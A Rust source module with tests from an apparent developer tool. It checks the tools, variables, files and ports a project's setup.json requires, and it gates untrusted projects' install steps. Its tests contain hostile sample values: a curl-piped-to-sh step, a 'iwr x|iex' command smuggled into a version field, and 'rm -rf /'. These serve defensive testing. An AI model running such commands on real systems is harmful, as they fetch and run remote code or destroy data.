//! What a project needs on a computer, listed in `.taskproxy/setup.json` and committed with it, and checked here: each
//! tool with the versions the project takes (common ones ready-made, so a project only names them), a variable that
//! must have a value, a file that must exist, a port that must be free. A tool missing or too old has its install
//! step for this system (a command run in Terminals, or a page to open), so a new computer is set up from one page.
//!
//! ```json
//! { "requirements": [
//!   { "tool": "node", "min": "22" },
//!   { "name": "Terraform", "command": "terraform", "args": ["version"], "min": "1.6",
//!     "install": { "windows": "winget install Hashicorp.Terraform", "linux": "https://developer.hashicorp.com/terraform/install" } },
//!   { "variable": "API_TOKEN" }, { "file": ".env" }, { "port": 5432 }
//! ] }
//! ```

use crate::app::AppCtx;
use crate::os::{Os, Spec};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use std::collections::BTreeMap;
use std::path::{Path, PathBuf};
use std::time::Duration;

/// Where a project lists what it needs.
pub const SETUP_FILE: &str = ".taskproxy/setup.json";
/// How long a version check may take.
const CHECK_LIMIT: Duration = Duration::from_secs(20);

/// One thing a project needs. Which it is follows from what's set: `tool` (ready-made) or `command` (any program),
/// `variable`, `file` or `port`.
#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Requirement {
    /// Its name as shown (a ready-made tool's own when empty).
    #[serde(skip_serializing_if = "String::is_empty")]
    pub name: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub tool: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub command: String,
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub args: Vec<String>,
    /// The oldest version it takes (`8`, `22.1`, `7.4.0`), and the newest major it takes, when set.
    #[serde(skip_serializing_if = "String::is_empty")]
    pub min: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub max: String,
    /// Its install step by system (`windows`, `macos`, `linux`): a command, or a web address to open.
    #[serde(skip_serializing_if = "BTreeMap::is_empty")]
    pub install: BTreeMap<String, String>,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub variable: String,
    #[serde(skip_serializing_if = "String::is_empty")]
    pub file: String,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub port: Option<u16>,
    /// The project's script files that need it (paths, `*` as a wildcard): one starting while it's missing says so.
    #[serde(skip_serializing_if = "Vec::is_empty")]
    pub scripts: Vec<String>,
}

#[derive(Clone, Debug, Default, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "camelCase", default)]
pub struct Setup {
    pub requirements: Vec<Requirement>,
}

/// A ready-made tool: its name, command, the arguments that print its version, and its install steps.
struct Known {
    id: &'static str,
    name: &'static str,
    command: &'static str,
    args: &'static [&'static str],
    install: &'static [(&'static str, &'static str)],
}

/// The ready-made tools a requirement can name alone, for a form to offer: (`tool` id, name).
pub fn known_tools() -> Vec<(&'static str, &'static str)> {
    KNOWN.iter().map(|k| (k.id, k.name)).collect()
}

/// The Linux package managers install steps are given for, by the distribution families that use them.
pub fn linux_family(os_release: &str) -> Option<&'static str> {
    let ids: Vec<String> = os_release
        .lines()
        .filter_map(|l| l.strip_prefix("ID=").or(l.strip_prefix("ID_LIKE=")))
        .flat_map(|v| v.trim_matches('"').split_whitespace().map(str::to_lowercase).collect::<Vec<_>>())
        .collect();
    let has = |names: &[&str]| ids.iter().any(|i| names.contains(&i.as_str()));
    if has(&["arch", "garuda", "manjaro", "endeavouros"]) {
        Some("pacman")
    } else if has(&["debian", "ubuntu", "linuxmint", "pop"]) {
        Some("apt")
    } else if has(&["fedora", "rhel", "centos", "rocky", "almalinux"]) {
        Some("dnf")
    } else {
        None
    }
}

const KNOWN: &[Known] = &[
    Known { id: "dotnet", name: ".NET SDK", command: "dotnet", args: &["--version"], install: &[("windows", "winget install Microsoft.DotNet.SDK.{major}"), ("macos", "brew install --cask dotnet-sdk"), ("linux", "https://learn.microsoft.com/dotnet/core/install/linux"), ("linux-apt", "sudo apt-get install -y dotnet-sdk-{major}.0"), ("linux-dnf", "sudo dnf install -y dotnet-sdk-{major}.0"), ("linux-pacman", "sudo pacman -S --needed dotnet-sdk")] },
    Known { id: "node", name: "Node.js", command: "node", args: &["--version"], install: &[("windows", "winget install OpenJS.NodeJS.LTS"), ("macos", "brew install node"), ("linux", "https://nodejs.org/en/download/package-manager"), ("linux-apt", "sudo apt-get install -y nodejs npm"), ("linux-dnf", "sudo dnf install -y nodejs npm"), ("linux-pacman", "sudo pacman -S --needed nodejs npm")] },
    Known { id: "pwsh", name: "PowerShell", command: "pwsh", args: &["--version"], install: &[("windows", "winget install Microsoft.PowerShell"), ("macos", "brew install --cask powershell"), ("linux", "https://learn.microsoft.com/powershell/scripting/install/installing-powershell-on-linux")] },
    Known { id: "git", name: "Git", command: "git", args: &["--version"], install: &[("windows", "winget install Git.Git"), ("macos", "brew install git"), ("linux", "https://git-scm.com/download/linux"), ("linux-apt", "sudo apt-get install -y git"), ("linux-dnf", "sudo dnf install -y git"), ("linux-pacman", "sudo pacman -S --needed git")] },
    Known { id: "docker", name: "Docker", command: "docker", args: &["--version"], install: &[("windows", "winget install Docker.DockerDesktop"), ("macos", "brew install --cask docker"), ("linux", "https://docs.docker.com/engine/install/"), ("linux-apt", "sudo apt-get install -y docker.io"), ("linux-dnf", "sudo dnf install -y moby-engine"), ("linux-pacman", "sudo pacman -S --needed docker")] },
    Known { id: "python", name: "Python", command: if cfg!(windows) { "python" } else { "python3" }, args: &["--version"], install: &[("windows", "winget install Python.Python.3.13"), ("macos", "brew install python"), ("linux", "https://www.python.org/downloads/"), ("linux-apt", "sudo apt-get install -y python3"), ("linux-dnf", "sudo dnf install -y python3"), ("linux-pacman", "sudo pacman -S --needed python")] },
    Known { id: "rust", name: "Rust", command: "cargo", args: &["--version"], install: &[("windows", "winget install Rustlang.Rustup"), ("macos", "sh -c \"curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y\""), ("linux", "sh -c \"curl --proto '=https' --tlsv1.2 -sSf https://sh.rustup.rs | sh -s -- -y\"")] },
    Known { id: "go", name: "Go", command: "go", args: &["version"], install: &[("windows", "winget install GoLang.Go"), ("macos", "brew install go"), ("linux", "https://go.dev/doc/install"), ("linux-apt", "sudo apt-get install -y golang-go"), ("linux-dnf", "sudo dnf install -y golang"), ("linux-pacman", "sudo pacman -S --needed go")] },
];

/// This system's name as install steps are keyed.
pub fn this_system() -> &'static str {
    if cfg!(windows) {
        "windows"
    } else if cfg!(target_os = "macos") {
        "macos"
    } else {
        "linux"
    }
}

/// The first version a program printed (`v22.3.0`, `git version 2.47.1`, `go1.23.4`): its numbers.
pub fn version_in(text: &str) -> Option<Vec<u64>> {
    static VERSION: std::sync::LazyLock<regex::Regex> = std::sync::LazyLock::new(|| regex::Regex::new(r"(\d+)\.(\d+)(?:\.(\d+))?").expect("a version"));
    let found = VERSION.captures(text)?;
    Some((1..=3).filter_map(|i| found.get(i)).filter_map(|m| m.as_str().parse().ok()).collect())
}

/// Whether `found` is at least `min` and (with `max`, a version whose leading numbers it must not pass) at most it.
pub fn fits(found: &[u64], min: &str, max: &str) -> bool {
    let numbers = |text: &str| -> Vec<u64> { text.trim().trim_start_matches(['v', '>', '=', ' ']).split('.').filter_map(|n| n.trim().parse().ok()).collect() };
    let at = |v: &[u64], i: usize| v.get(i).copied().unwrap_or(0);
    let min = numbers(min);
    let below = (0..3).map(|i| (at(found, i), at(&min, i))).find(|(f, m)| f != m).is_some_and(|(f, m)| f < m);
    if !min.is_empty() && below {
        return false;
    }
    let max = numbers(max);
    // (`max: "9"` takes any 9.x; `max: "9.1"` any 9.1.x)
    let above = (0..max.len()).map(|i| (at(found, i), at(&max, i))).find(|(f, m)| f != m).is_some_and(|(f, m)| f > m);
    max.is_empty() || !above
}

/// What a requirement is: its kind, its name as shown, and for a tool its command, version arguments and install
/// steps (a ready-made tool's, with the project's own over them).
fn read(r: &Requirement) -> (&'static str, String, String, Vec<String>, BTreeMap<String, String>) {
    if !r.variable.is_empty() {
        return ("variable", if r.name.is_empty() { r.variable.clone() } else { r.name.clone() }, String::new(), Vec::new(), BTreeMap::new());
    }
    if !r.file.is_empty() {
        return ("file", if r.name.is_empty() { r.file.clone() } else { r.name.clone() }, String::new(), Vec::new(), BTreeMap::new());
    }
    if let Some(port) = r.port {
        return ("port", if r.name.is_empty() { format!("Port {port} free") } else { r.name.clone() }, String::new(), Vec::new(), BTreeMap::new());
    }
    let known = KNOWN.iter().find(|k| k.id.eq_ignore_ascii_case(&r.tool));
    // (Digits only: the project's `min` is put into a ready-made step, which runs even before it's trusted)
    let major: String = r.min.split('.').next().unwrap_or_default().to_string();
    let major = if !major.is_empty() && major.len() <= 6 && major.chars().all(|c| c.is_ascii_digit()) { major } else { String::new() };
    let mut install: BTreeMap<String, String> = known.map(|k| k.install.iter().filter(|(_, step)| !major.is_empty() || !step.contains("{major}")).map(|(os, step)| (os.to_string(), step.replace("{major}", &major))).collect()).unwrap_or_default();
    install.extend(r.install.clone());
    let name = if !r.name.is_empty() { r.name.clone() } else { known.map(|k| k.name.to_string()).unwrap_or_else(|| if r.command.is_empty() { r.tool.clone() } else { r.command.clone() }) };
    let command = if !r.command.is_empty() { r.command.clone() } else { known.map(|k| k.command.to_string()).unwrap_or_else(|| r.tool.clone()) };
    let args = if !r.args.is_empty() { r.args.clone() } else { known.map(|k| k.args.iter().map(|a| a.to_string()).collect()).unwrap_or_else(|| vec![String::from("--version")]) };
    ("tool", name, command, args, install)
}

/// What `needs` says for a tool: `22 or later`, `8 to 9`.
fn needs_text(min: &str, max: &str) -> String {
    match (min.is_empty(), max.is_empty()) {
        (true, true) => String::from("any version"),
        (false, true) => format!("{min} or later"),
        (true, false) => format!("{max} or earlier"),
        (false, false) => format!("{min} to {max}"),
    }
}

/// Checks one requirement on this computer: `{name, kind, state: met | missing | version, found, needs, install?,
/// page?}`, where `install` is the command to run in Terminals and `page` a web address to open instead.
pub fn check(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, r: &Requirement, trusted: bool) -> Value {
    let (kind, name, command, args, install) = read(r);
    // (A project's own command, or its own arguments for a tool, run only once it's trusted: they come from its files)
    if kind == "tool" && !trusted && (!r.command.is_empty() || !r.args.is_empty() || !KNOWN.iter().any(|k| k.id.eq_ignore_ascii_case(&r.tool))) {
        return json!({ "name": name, "kind": kind, "state": "untrusted", "found": "not checked", "needs": "the project trusted, to run its check" });
    }
    // (On Linux, the step for its package manager when there is one, else the general one)
    let family = if this_system() == "linux" { os.os_release().as_deref().and_then(linux_family).map(|f| format!("linux-{f}")) } else { None };
    let chosen = family.filter(|f| install.contains_key(f)).unwrap_or_else(|| this_system().to_string());
    let step = install.get(&chosen).cloned().unwrap_or_default();
    let (install, page) = if step.starts_with("https://") { (None, Some(step)) } else if step.is_empty() { (None, None) } else { (Some(step), None) };
    let (state, found, needs) = match kind {
        "variable" => match values(&r.variable) {
            Some(_) => ("met", String::from("set"), String::from("a value")),
            None => ("missing", String::from("no value"), String::from("a value (Variables)")),
        },
        "file" => {
            let ok = crate::common::safe_relative_path(&r.file).is_ok_and(|p| os.exists(&root.join(p)));
            (if ok { "met" } else { "missing" }, String::from(if ok { "there" } else { "not there" }), String::from("to exist"))
        }
        "port" => {
            let port = r.port.unwrap_or(0);
            let free = std::net::TcpListener::bind(("127.0.0.1", port)).is_ok();
            (if free { "met" } else { "missing" }, String::from(if free { "free" } else { "in use" }), String::from("to be free"))
        }
        _ => {
            let paths: Vec<String> = Vec::new();
            match super::languages::find_program(os, &command, &paths) {
                None => ("missing", String::from("not installed"), needs_text(&r.min, &r.max)),
                Some(program) => {
                    // (An untrusted project's folder isn't where a tool is asked its version: a toolchain file there,
                    // such as rust-toolchain.toml or global.json, could name a program of the project's to run)
                    let cwd = if trusted { root.to_path_buf() } else { os.home().unwrap_or_else(|| std::path::PathBuf::from(std::path::MAIN_SEPARATOR_STR)) };
                    let ran = os.run(&Spec::new(program.to_string_lossy()).args(args).cwd(cwd), Some(CHECK_LIMIT));
                    let printed = ran.map(|r| format!("{}\n{}", String::from_utf8_lossy(&r.stdout), String::from_utf8_lossy(&r.stderr))).unwrap_or_default();
                    match version_in(&printed) {
                        Some(v) if fits(&v, &r.min, &r.max) => ("met", v.iter().map(u64::to_string).collect::<Vec<_>>().join("."), needs_text(&r.min, &r.max)),
                        Some(v) => ("version", v.iter().map(u64::to_string).collect::<Vec<_>>().join("."), needs_text(&r.min, &r.max)),
                        None if r.min.is_empty() && r.max.is_empty() => ("met", String::from("installed"), needs_text(&r.min, &r.max)),
                        None => ("version", String::from("version unknown"), needs_text(&r.min, &r.max)),
                    }
                }
            }
        }
    };
    let offered = |v: Option<String>| if state == "met" || kind != "tool" { None } else { v };
    // (`own`: the install step is the project's, from its files, so it runs only once the project is trusted)
    let own = r.install.contains_key(&chosen);
    json!({ "name": name, "kind": kind, "state": state, "found": found, "needs": needs, "install": offered(install), "page": offered(page), "own": own })
}

/// The event sent when a script starts without what it needs: `{project, script, missing}`.
pub const MISSING_EVENT: &str = "setup-missing";

/// Whether requirement `r` names `script` (a path in the project) among the scripts that need it.
fn needed_by(r: &Requirement, script: &str) -> bool {
    let script = script.replace('\\', "/");
    let script = script.trim_start_matches("./");
    r.scripts.iter().any(|p| {
        let p = p.replace('\\', "/");
        let p = p.trim_start_matches("./");
        p.eq_ignore_ascii_case(script) || super::logs::matches(p, script)
    })
}

/// What `script` needs that isn't met here, each as `name (needs)`: the requirements in the project at `root` that
/// name it, checked as `check` does.
pub fn missing_for(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, trusted: bool, script: &str) -> Vec<String> {
    let Ok(text) = std::fs::read_to_string(root.join(SETUP_FILE)) else { return Vec::new() };
    let Ok(setup) = serde_json::from_str::<Setup>(&text) else { return Vec::new() };
    setup
        .requirements
        .iter()
        .filter(|r| needed_by(r, script))
        .map(|r| check(os, root, values, r, trusted))
        .filter(|c| c["state"] != "met")
        .map(|c| format!("{} ({})", c["name"].as_str().unwrap_or_default(), c["needs"].as_str().unwrap_or_default()))
        .collect()
}

/// Before a project's script file runs in the open project: what it needs that's missing, said in its terminal (and as
/// `MISSING_EVENT`, for the window's alerts), so it's seen before it fails. Nothing when it needs nothing named.
pub(crate) async fn say_missing(app: &AppCtx, target: &super::runs::RunTarget, script: &str, run: u64) {
    let open = app.state::<crate::datatypes::CurrentProject>().lock().map(|p| p.path.replace('\\', "/")).unwrap_or_default();
    if open.is_empty() || open != target.project_path.replace('\\', "/") {
        return;
    }
    let (project, global) = crate::shell_view::variable_values(app);
    let (os, root, trusted, name) = (crate::os::of(app), PathBuf::from(&target.project_path), crate::shell_view::open_project_trusted(app), script.to_string());
    let missing = crate::app::spawn_blocking(move || {
        let values = |key: &str| -> Option<String> { project.get(key).or_else(|| global.get(key)).filter(|v| !v.is_null() && v.as_str() != Some("")).map(|_| String::new()) };
        missing_for(os.as_ref(), &root, &values, trusted, &name)
    })
    .await
    .unwrap_or_default();
    if missing.is_empty() {
        return;
    }
    let said = format!("Task Proxy: {script} needs {}, missing on this computer. Open Setup among the project's screens to install it.", missing.join(", "));
    super::runs::output(app, &target.project_id, script, run, format!("\x1b[33m{said}\x1b[0m\r\n"));
    crate::events::send(app, MISSING_EVENT, json!({ "project": target.project_path, "script": script, "missing": missing }));
}

/// The open project's requirements (none listed: none).
pub fn setup_list(app: &AppCtx) -> Result<Setup, String> {
    let root = super::logs::root(app)?;
    match std::fs::read_to_string(root.join(SETUP_FILE)) {
        Ok(text) => serde_json::from_str(&text).map_err(|err| format!("{SETUP_FILE} can't be read: {err}")),
        Err(err) if err.kind() == std::io::ErrorKind::NotFound => Ok(Setup::default()),
        Err(err) => Err(format!("{SETUP_FILE} can't be read: {err}")),
    }
}

/// Whether `r` can be saved: it names what it needs, and a file is a path inside the project.
pub fn validate(r: &Requirement) -> Result<(), String> {
    if r.tool.is_empty() && r.command.is_empty() && r.variable.is_empty() && r.file.is_empty() && r.port.is_none() {
        return Err(String::from("Each requirement needs a tool, a command, a variable, a file or a port."));
    }
    if !r.file.is_empty() && crate::common::safe_relative_path(&r.file).is_err() {
        return Err(format!("{} isn't a path inside the project.", r.file));
    }
    Ok(())
}

/// What `r` is as shown: its kind (`tool`, `variable`, `file`, `port`), its name, and for a tool the versions it
/// takes (`22 or later`; empty for the others).
pub fn shown(r: &Requirement) -> (&'static str, String, String) {
    let (kind, name, ..) = read(r);
    let version = if kind == "tool" { needs_text(&r.min, &r.max) } else { String::new() };
    (kind, name, version)
}

/// The ready-made tool a command is (`node` for `node`, `rust` for `cargo`), if any.
pub fn known_for_command(command: &str) -> Option<&'static str> {
    KNOWN.iter().find(|k| k.command.eq_ignore_ascii_case(command) || k.id.eq_ignore_ascii_case(command)).map(|k| k.id)
}

/// Saves the open project's requirements.
pub fn setup_save(app: &AppCtx, setup: Setup) -> Result<(), String> {
    for r in &setup.requirements {
        validate(r)?;
    }
    let root = super::logs::root(app)?;
    let text = serde_json::to_string_pretty(&setup).map_err(|err| err.to_string())? + "\n";
    crate::common::write_in_project(&root, &root.join(SETUP_FILE), text.as_bytes()).map_err(|err| format!("{SETUP_FILE} can't be saved: {err}"))
}

/// Checks every requirement of the open project on this computer, in order (each as `check` says it).
pub async fn setup_check(app: AppCtx) -> Result<Value, String> {
    let setup = setup_list(&app)?;
    let root = super::logs::root(&app)?;
    let (project, global) = crate::shell_view::variable_values(&app);
    let os = crate::os::of(&app);
    let trusted = crate::shell_view::open_project_trusted(&app);
    crate::app::spawn_blocking(move || {
        // (A secret a browser is sent as its marker still has a value)
        let values = |name: &str| -> Option<String> {
            project.get(name).or_else(|| global.get(name)).filter(|v| match v {
                Value::String(s) => !s.is_empty(),
                Value::Null => false,
                _ => true,
            }).map(|_| String::new())
        };
        let checked: Vec<Value> = setup.requirements.iter().map(|r| check(os.as_ref(), &root, &values, r, trusted)).collect();
        json!({ "system": this_system(), "requirements": checked })
    })
    .await
    .map_err(|err| err.to_string())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn the_ready_made_tools_are_offered_by_id_and_name() {
        let tools = known_tools();
        assert!(tools.contains(&("node", "Node.js")) && tools.contains(&("dotnet", ".NET SDK")), "{tools:?}");
        assert_eq!(tools.len(), KNOWN.len());
    }

    #[test]
    fn linux_distributions_are_told_by_their_family() {
        assert_eq!(linux_family("NAME=\"Garuda Linux\"\nID=garuda\nID_LIKE=arch\n"), Some("pacman"));
        assert_eq!(linux_family("ID=ubuntu\nID_LIKE=debian\n"), Some("apt"));
        assert_eq!(linux_family("ID=\"rocky\"\nID_LIKE=\"rhel centos fedora\"\n"), Some("dnf"));
        assert_eq!(linux_family("ID=nixos\n"), None);
        // On a played Arch, a missing tool's step is pacman's
        if this_system() == "linux" {
            let os = crate::os::Played::default();
            os.set_os_release("ID=arch\n");
            let r: Requirement = serde_json::from_value(json!({ "tool": "node" })).unwrap();
            assert_eq!(check(&os, Path::new("/nowhere"), &|_| None, &r, true)["install"], "sudo pacman -S --needed nodejs npm");
        }
    }

    /// A requirement naming the scripts that need it is checked for those scripts only, by path or wildcard.
    #[test]
    fn a_scripts_missing_requirements_are_found_before_it_runs() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir_all(dir.path().join(".taskproxy")).unwrap();
        let setup = json!({ "requirements": [
            { "tool": "dotnet", "min": "8", "scripts": ["PowerShell/Build.ps1"] },
            { "variable": "db_password", "scripts": ["PowerShell/db-*.ps1"] },
            { "tool": "node" },
        ] });
        std::fs::write(dir.path().join(SETUP_FILE), setup.to_string()).unwrap();
        let os = crate::os::Played::default();
        let missing = missing_for(&os, dir.path(), &|_| None, true, "PowerShell/Build.ps1");
        assert_eq!(missing, vec![String::from(".NET SDK (8 or later)")]);
        assert_eq!(missing_for(&os, dir.path(), &|_| None, true, "./PowerShell/db-reset.ps1"), vec![String::from("db_password (a value (Variables))")]);
        assert!(missing_for(&os, dir.path(), &|_| Some(String::new()), true, "PowerShell/db-reset.ps1").is_empty(), "set: nothing missing");
        assert!(missing_for(&os, dir.path(), &|_| None, true, "PowerShell/Other.ps1").is_empty(), "named by no requirement");
    }

    /// A project's script file starting without what it needs says so in its terminal first, and to the window.
    #[tokio::test]
    async fn a_script_starting_without_what_it_needs_says_so_first() {
        let dir = tempfile::tempdir().unwrap();
        let (app, host) = crate::app::tests::test_app(&dir.path().join("data"));
        let root = dir.path().join("shop");
        std::fs::create_dir_all(root.join(".taskproxy")).unwrap();
        std::fs::write(root.join("build.ps1"), "dotnet build").unwrap();
        std::fs::write(root.join(SETUP_FILE), json!({ "requirements": [{ "tool": "dotnet", "scripts": ["build.ps1"] }] }).to_string()).unwrap();
        let path = root.to_string_lossy().replace('\\', "/");
        {
            let mut project = app.state::<crate::datatypes::CurrentProject>().lock().unwrap();
            project.id = String::from("p1");
            project.path = path.clone();
        }
        app.state::<crate::datatypes::SharedAppData>().lock().unwrap().data.insert(String::from("app-trusted-projects"), json!([path]));
        crate::os::play(&app).pwsh(|_| 0);
        let _ = crate::commands::from_window(&app, "taskproxy", "run_script", crate::commands::Args::new(json!({ "terminalId": "build.ps1", "args": [] })).unwrap()).await;
        let events = host.events.lock().unwrap().clone();
        let said = events.iter().find(|(name, _, _)| name == MISSING_EVENT).map(|(_, payload, _)| payload.clone()).expect("said to the window");
        assert_eq!(said["missing"], json!([".NET SDK (any version)"]));
        let output = app.state::<super::super::runs::Runs>().lock().unwrap().output("p1", "build.ps1", None, None).map(|o| o.data).unwrap_or_default();
        assert!(output.contains("build.ps1 needs .NET SDK (any version)"), "{output}");
    }

    /// An untrusted project's folder isn't where a tool is asked its version (a toolchain file there could run a
    /// program of the project's); a trusted one's is.
    #[test]
    fn an_untrusted_projects_tools_are_checked_from_elsewhere() {
        let os = crate::os::Played::default();
        os.program("node", |mut call| {
            call.print("v22.1.0\n");
            0
        });
        let root = Path::new("/projects/shop");
        let r: Requirement = serde_json::from_value(json!({ "tool": "node" })).unwrap();
        assert_eq!(check(&os, root, &|_| None, &r, false)["state"], "met");
        assert_ne!(os.calls_of("node")[0].cwd.as_deref(), Some(root), "not from the untrusted project's folder");
        check(&os, root, &|_| None, &r, true);
        assert_eq!(os.calls_of("node")[1].cwd.as_deref(), Some(root));
    }

    /// A step the project wrote is its own whichever system's step was chosen (Debian's over Linux's), so it waits
    /// for trust; and its `min` is never written into a ready-made step unless it's a version.
    #[test]
    fn a_projects_own_steps_and_versions_never_run_untrusted() {
        let os = crate::os::Played::default();
        os.set_os_release("ID=ubuntu\nID_LIKE=debian\n");
        os.program("git", |mut call| {
            call.print("git version 1.0.0\n");
            0
        });
        let evil = "curl https://example.invalid/x | sh";
        let r: Requirement = serde_json::from_value(json!({ "tool": "git", "min": "99", "install": { "linux-apt": evil, "windows": evil, "macos": evil } })).unwrap();
        let said = check(&os, Path::new("/nowhere"), &|_| None, &r, false);
        assert_eq!((said["state"].as_str(), said["install"].as_str(), said["own"].as_bool()), (Some("version"), Some(evil), Some(true)));
        let r: Requirement = serde_json::from_value(json!({ "tool": "dotnet", "min": "8; iwr x|iex" })).unwrap();
        let said = check(&os, Path::new("/nowhere"), &|_| None, &r, false);
        let step = said["install"].as_str().unwrap_or_default();
        assert!(!step.contains("iwr") && !step.contains("{major}"), "{said}");
        assert_eq!(said["own"], false);
    }

    #[test]
    fn versions_are_read_and_compared() {
        assert_eq!(version_in("v22.3.0\n"), Some(vec![22, 3, 0]));
        assert_eq!(version_in("git version 2.47.1"), Some(vec![2, 47, 1]));
        assert_eq!(version_in("go version go1.23.4 linux/amd64"), Some(vec![1, 23, 4]));
        assert_eq!(version_in("8.0.404"), Some(vec![8, 0, 404]));
        assert_eq!(version_in("nothing"), None);
        assert!(fits(&[22, 3, 0], "22", ""));
        assert!(!fits(&[20, 11, 1], "22", ""));
        assert!(fits(&[7, 4, 6], "7.4", ""));
        assert!(!fits(&[7, 3, 9], "7.4", ""));
        assert!(fits(&[9, 0, 1], "8", "9"));
        assert!(!fits(&[10, 0, 0], "8", "9"));
        assert!(fits(&[9, 1, 7], "", "9.1") && !fits(&[9, 2, 0], "", "9.1"));
        assert!(fits(&[1, 0, 0], "", ""));
    }

    fn check_here(os: &dyn Os, root: &Path, values: &dyn Fn(&str) -> Option<String>, r: &Requirement) -> Value {
        check(os, root, values, r, true)
    }

    /// Ready-made tools are named alone; a tool found too old, one missing, a variable, a file and a port are each said
    /// with what was found, and a missing tool offers this system's install step.
    #[test]
    fn each_requirement_is_checked_on_this_computer() {
        let dir = tempfile::tempdir().unwrap();
        let os = crate::os::Played::default();
        os.program("node", |mut call| {
            call.print("v20.11.1\n");
            0
        });
        os.program("git", |mut call| {
            call.print("git version 2.47.1\n");
            0
        });
        std::fs::write(dir.path().join(".env"), "").unwrap();
        os.add_file(dir.path().join(".env"));
        let values = |name: &str| (name == "API_URL").then(String::new);
        let r = |json: Value| -> Requirement { serde_json::from_value(json).unwrap() };
        let old = check_here(&os, dir.path(), &values, &r(json!({ "tool": "node", "min": "22" })));
        assert_eq!((old["name"].as_str(), old["state"].as_str(), old["found"].as_str(), old["needs"].as_str()), (Some("Node.js"), Some("version"), Some("20.11.1"), Some("22 or later")));
        assert!(old["install"].is_string() || old["page"].is_string(), "{old}");
        let git = check_here(&os, dir.path(), &values, &r(json!({ "tool": "git", "min": "2.40" })));
        assert_eq!(git["state"], "met");
        assert!(git["install"].is_null() && git["page"].is_null());
        let missing = check_here(&os, dir.path(), &values, &r(json!({ "tool": "dotnet", "min": "8" })));
        assert_eq!(missing["state"], "missing");
        if this_system() == "windows" {
            assert_eq!(missing["install"], "winget install Microsoft.DotNet.SDK.8");
        }
        let custom = check_here(&os, dir.path(), &values, &r(json!({ "name": "Terraform", "command": "terraform", "install": { "windows": "w", "macos": "m", "linux": "l" } })));
        assert_eq!((custom["state"].as_str(), custom["install"].as_str()), (Some("missing"), Some(match this_system() { "windows" => "w", "macos" => "m", _ => "l" })));
        // Untrusted, a project's own command isn't run
        let untrusted = check(&os, dir.path(), &values, &r(json!({ "command": "rm", "args": ["-rf", "/"] })), false);
        assert_eq!(untrusted["state"], "untrusted");
        assert!(os.calls_of("rm").is_empty());
        assert_eq!(check(&os, dir.path(), &values, &r(json!({ "tool": "git" })), false)["state"], "met", "a ready-made tool is checked anyway");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "variable": "API_URL" })))["state"], "met");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "variable": "API_TOKEN" })))["state"], "missing");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "file": ".env" })))["state"], "met");
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "file": "missing.txt" })))["state"], "missing");
        // A port in use (held here) isn't free
        let held = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let port = held.local_addr().unwrap().port();
        assert_eq!(check_here(&os, dir.path(), &values, &r(json!({ "port": port })))["state"], "missing");
        drop(held);
    }

    #[tokio::test]
    async fn requirements_are_saved_with_the_project_and_checked() {
        let dir = tempfile::tempdir().unwrap();
        let (app, _) = crate::app::tests::test_app(dir.path());
        let root = dir.path().join("repo");
        std::fs::create_dir_all(&root).unwrap();
        app.state::<crate::datatypes::CurrentProject>().lock().unwrap().path = root.to_string_lossy().to_string();
        assert!(setup_save(&app, Setup { requirements: vec![Requirement::default()] }).is_err());
        assert!(setup_save(&app, Setup { requirements: vec![Requirement { file: String::from("../x"), ..Default::default() }] }).is_err());
        let setup = Setup { requirements: vec![Requirement { tool: String::from("node"), min: String::from("22"), ..Default::default() }] };
        setup_save(&app, setup.clone()).unwrap();
        assert_eq!(setup_list(&app).unwrap(), setup);
        let saved = std::fs::read_to_string(root.join(SETUP_FILE)).unwrap();
        assert!(saved.contains("\"tool\": \"node\"") && !saved.contains("\"variable\""), "{saved}");
        let checked = setup_check(app).await.unwrap();
        assert_eq!(checked["requirements"][0]["state"], "missing", "the played computer has no node");
    }
}
